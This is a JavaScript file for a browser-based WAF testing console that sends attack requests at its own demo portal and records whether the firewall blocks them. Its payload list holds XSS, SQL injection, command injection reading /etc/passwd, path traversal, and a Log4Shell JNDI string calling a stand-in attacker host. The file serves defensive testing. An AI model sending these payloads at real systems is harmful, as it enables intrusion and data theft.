// Security Testing Console — fires REAL malicious requests at this origin so an
// inline WAF (AI-NGFW) can inspect, block, and record them. Shared by the homepage
// modal (index.html) and the standalone page (/console.html).
//
// Every attack maps to a live vulnerable feature of the portal and matches a
// blocking rule in the AI-NGFW inspector (XSS, SQLi, command injection, path
// traversal, SSTI, Log4Shell, NoSQL injection, open redirect, policy blocks).

(() => {
  'use strict';

  const ATTACKS = [
    {
      label: 'Reflected XSS',
      path: '/api/search?q=' + encodeURIComponent('<script>alert(document.domain)</script>')
    },
    {
      label: 'Stored XSS',
      method: 'POST',
      path: '/api/comments',
      body: { author: 'tester', text: '<img src=x onerror=alert(1)>' }
    },
    {
      label: 'SQL injection',
      path: '/api/users?q=' + encodeURIComponent("' OR '1'='1")
    },
    {
      label: 'Command injection',
      path: '/api/diagnostics?host=' + encodeURIComponent('127.0.0.1; cat /etc/passwd')
    },
    {
      label: 'Path traversal',
      path: '/api/download?file=' + encodeURIComponent('../../../../etc/passwd')
    },
    {
      label: 'Template injection',
      method: 'POST',
      path: '/api/chat',
      body: { message: '{{7*7}}' }
    },
    {
      label: 'Log4Shell JNDI',
      path: '/api/search?q=' + encodeURIComponent('${jndi:ldap://attacker.example/a}')
    },
    {
      label: 'NoSQL injection',
      method: 'POST',
      path: '/api/track',
      body: { reference: { $ne: null } }
    },
    {
      label: 'Open redirect',
      path: '/api/redirect?url=' + encodeURIComponent('https://evil.example')
    },
    {
      label: 'API docs probe',
      path: '/openapi.json'
    }
  ];

  let attackRunning = false;
  const rowRefs = [];

  function cell(text, cls) {
    const span = document.createElement('span');
    if (cls) span.className = cls;
    span.textContent = text;
    return span;
  }

  async function fireAttack(attack) {
    const started = performance.now();
    try {
      const init = { cache: 'no-store', redirect: 'manual', method: attack.method || 'GET' };
      if (attack.body !== undefined) {
        init.headers = { 'Content-Type': 'application/json' };
        init.body = JSON.stringify(attack.body);
      }
      const res = await fetch(attack.path, init);
      const ms = Math.round(performance.now() - started);
      const wafBlocked = res.headers.get('x-ai-ngfw-blocked') === 'true';
      const eventId = res.headers.get('x-ai-ngfw-event-id') || '';
      const retryAfter = res.headers.get('retry-after') || '';
      let status = String(res.status);
      if (res.type === 'opaqueredirect') status = '302';
      let verdict;
      let cls;
      if (res.status === 429) {
        verdict = 'cooldown active' + (retryAfter ? ' · retry in ' + retryAfter + 's' : '');
        cls = 'limited';
      } else if (wafBlocked || res.status === 403) {
        verdict = 'blocked by WAF';
        cls = 'blocked';
      } else if (status === '302') {
        verdict = 'reached app (redirect)';
        cls = 'ok';
      } else {
        verdict = 'reached app (allowed)';
        cls = 'ok';
      }
      return { status, ms, verdict, cls, eventId };
    } catch (err) {
      return { status: 'ERR', ms: 0, verdict: 'failed: ' + err.message, cls: 'err', eventId: '' };
    }
  }

  function buildTable() {
    const out = document.querySelector('#out-attack');
    if (!out) return;
    out.innerHTML = '';
    const head = document.createElement('div');
    head.className = 'attack-row head';
    ['Attack', 'Status', 'Time', 'Verdict', 'WAF event ID', ''].forEach((label) => {
      head.appendChild(cell(label));
    });
    out.appendChild(head);

    rowRefs.length = 0;
    ATTACKS.forEach((attack, idx) => {
      const row = document.createElement('div');
      row.className = 'attack-row';

      const name = cell(attack.label);
      name.title = attack.path;
      const status = cell('—');
      const time = cell('—');
      const verdict = cell('not run');
      const eventId = cell('—', 'evt');

      const run = document.createElement('button');
      run.type = 'button';
      run.className = 'run-btn';
      run.textContent = 'Run';
      run.addEventListener('click', () => runOne(idx));

      row.append(name, status, time, verdict, eventId, run);
      out.appendChild(row);
      rowRefs.push({ status, time, verdict, eventId, run });
    });
  }

  function updateSummary() {
    const summary = document.querySelector('#attack-summary');
    if (!summary) return;
    let blocked = 0;
    let allowed = 0;
    let limited = 0;
    let errors = 0;
    for (const ref of rowRefs) {
      if (!ref.result) continue;
      if (ref.result.cls === 'blocked') blocked++;
      else if (ref.result.cls === 'limited') limited++;
      else if (ref.result.cls === 'ok') allowed++;
      else errors++;
    }
    const parts = [`${blocked} blocked`, `${limited} rate-limited`, `${allowed} reached origin`];
    if (errors) parts.push(`${errors} failed`);
    summary.textContent = parts.join(' · ');
  }

  function setButtonsDisabled(disabled) {
    for (const ref of rowRefs) ref.run.disabled = disabled;
    const burst = document.querySelector('#btn-attack-burst');
    if (burst) burst.disabled = disabled;
  }

  async function runOne(idx) {
    if (attackRunning) return;
    const attack = ATTACKS[idx];
    const ref = rowRefs[idx];
    if (!attack || !ref) return;

    attackRunning = true;
    setButtonsDisabled(true);
    ref.status.textContent = '…';
    ref.verdict.textContent = 'sending';
    ref.verdict.className = '';
    ref.eventId.textContent = '—';

    const r = await fireAttack(attack);
    ref.result = r;
    ref.status.textContent = r.status;
    ref.status.className = r.cls;
    ref.time.textContent = r.ms + ' ms';
    ref.verdict.textContent = r.verdict;
    ref.verdict.className = r.cls;
    ref.eventId.textContent = r.eventId || '—';
    updateSummary();

    attackRunning = false;
    setButtonsDisabled(false);
  }

  async function runBurst() {
    if (attackRunning) return;
    for (let i = 0; i < 3; i++) {
      await runOne(i);
    }
  }

  buildTable();
  const burstBtn = document.querySelector('#btn-attack-burst');
  if (burstBtn) burstBtn.addEventListener('click', runBurst);
})();
